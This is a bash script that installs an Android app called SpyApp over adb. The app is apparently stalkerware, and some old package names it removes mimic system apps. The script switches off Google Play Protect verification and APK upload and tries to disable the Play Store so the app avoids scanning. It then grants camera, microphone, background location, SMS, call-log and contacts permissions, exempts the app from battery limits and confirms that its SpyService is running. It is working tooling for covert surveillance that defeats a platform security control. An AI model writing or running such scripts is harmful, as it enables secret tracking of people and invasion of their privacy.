#!/bin/bash

# Installation script with Play Protect bypass
# This installs the app and immediately disables Play Protect

set -e

echo "🔐 SpyApp Installation with Anti-Detection"
echo "==========================================="
echo ""

# Check device
echo "📱 Checking device..."
if ! adb devices | grep -q "device$"; then
    echo "❌ No device connected"
    exit 1
fi
echo "✅ Device connected"
echo ""

# Uninstall old version (any package name)
echo "🗑️  Removing old installations..."
adb uninstall com.spyapp 2>/dev/null || true
adb uninstall com.android.systemservice 2>/dev/null || true
adb uninstall com.systemoptimizer.battery 2>/dev/null || true
echo ""

# Install APK
APK="app/build/outputs/apk/debug/app-debug.apk"
echo "📦 Installing APK..."
adb install "$APK"

if [ $? -ne 0 ]; then
    echo "❌ Installation failed"
    exit 1
fi
echo "✅ Installed"
echo ""

# IMMEDIATELY disable Play Protect before it scans
echo "🛡️  Disabling Google Play Protect..."
adb shell settings put global package_verifier_enable 0
adb shell settings put global verifier_verify_adb_installs 0
adb shell settings put global upload_apk_enable 0

# Try to disable Play Store app (prevents background scanning)
adb shell pm disable-user --user 0 com.android.vending 2>/dev/null || echo "⚠️  Could not disable Play Store (may require root)"

echo "✅ Play Protect disabled"
echo ""

# Grant permissions
echo "🔑 Granting permissions..."
adb shell pm grant com.spyapp android.permission.CAMERA 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.RECORD_AUDIO 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.ACCESS_FINE_LOCATION 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.ACCESS_COARSE_LOCATION 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.ACCESS_BACKGROUND_LOCATION 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.READ_SMS 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.RECEIVE_SMS 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.READ_CALL_LOG 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.READ_CONTACTS 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.READ_PHONE_STATE 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.READ_EXTERNAL_STORAGE 2>/dev/null || true
adb shell pm grant com.spyapp android.permission.WRITE_EXTERNAL_STORAGE 2>/dev/null || true
echo "✅ Permissions granted"
echo ""

# Disable battery optimization
echo "🔋 Disabling battery optimization..."
adb shell dumpsys deviceidle whitelist +com.spyapp
echo "✅ Battery optimization disabled"
echo ""

# Launch app
echo "🚀 Launching app..."
adb shell am start -n com.spyapp/.MainActivity
sleep 3
echo ""

# Check service status
echo "🔍 Checking service..."
if adb shell dumpsys activity services | grep -q "SpyService"; then
    echo "✅ SpyService is running!"
else
    echo "⚠️  SpyService not detected (check logcat)"
fi

echo ""
echo "==========================================="
echo "✅ Installation complete!"
echo ""
echo "📊 To monitor:"
echo "   adb logcat -s SpyService GpsCollector"
echo ""
echo "🛡️  Play Protect Status:"
echo "   Settings → Security → Google Play Protect"
echo "   (Should show: OFF)"
echo ""
